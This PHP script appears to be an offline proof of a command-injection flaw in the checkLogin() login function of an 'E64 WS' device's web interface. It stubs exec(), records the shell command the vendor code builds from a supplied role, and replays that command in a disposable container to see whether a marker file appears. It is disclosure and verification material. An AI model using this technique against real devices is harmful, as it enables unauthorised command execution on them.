<?php
// Offline proof of the command injection in the E64 WS web interface's checkLogin(). Runs the
// vendor's unmodified checkLogin.php with exec() replaced by a stub that only records the command,
// then plays the recorded command to /bin/sh in a disposable container where sudo and sqlite3 do
// not exist.
//
// Nothing here talks to a grinder. See run.sh. The role named on the command line is what
// checkLogin() is asked about; the stub answers as sqlite3 does for "the row exists and is empty".

const MARKER = '/tmp/coffee-proof-marker';

// Installed in place of the real exec() via php -d disable_functions=exec.
function exec( $command, &$output = null, &$result_code = null )
{
	$GLOBALS['recorded'][] = $command;
	$output = array( "value", "" );
	$result_code = 0;
	return "";
}

// Make the vendor's isHsg() true, as it is on an E64 WS.
@mkdir( "/usr/local/bin", 0777, true );
file_put_contents( "/usr/local/bin/HEM-HSG-HMI-S01-Version.json", '{"VERSION_NO":"01.16","BUILD_NO":"24","BUILD_DATE":"x","VERSION_INT":10160024}' );

require "/www/checkLogin.php";

$role = $argv[1];
@unlink( MARKER );

checkLogin( $role, "irrelevant" );

echo "userRole as supplied: " . $role . "\n";
if ( empty( $GLOBALS['recorded'] ) )
{
	echo "checkLogin() ran no command: this is not the E64 WS's checkLogin.php\n";
	exit( 1 );
}
echo "shell command built by checkLogin():\n    " . $GLOBALS['recorded'][0] . "\n";

// Play the vendor-built command to a shell. In this container sudo and sqlite3 are absent, so only
// the injected segment can have an effect.
$rc = null;
system( "/bin/sh -c " . escapeshellarg( $GLOBALS['recorded'][0] ) . " 2>/tmp/err.txt", $rc );
echo "sh exit code: {$rc}\n";
// Whether the marker appeared is for run.sh to read: in the control case it must not.
echo "marker file exists afterwards: " . ( file_exists( MARKER ) ? "YES" : "no" ) . "\n";
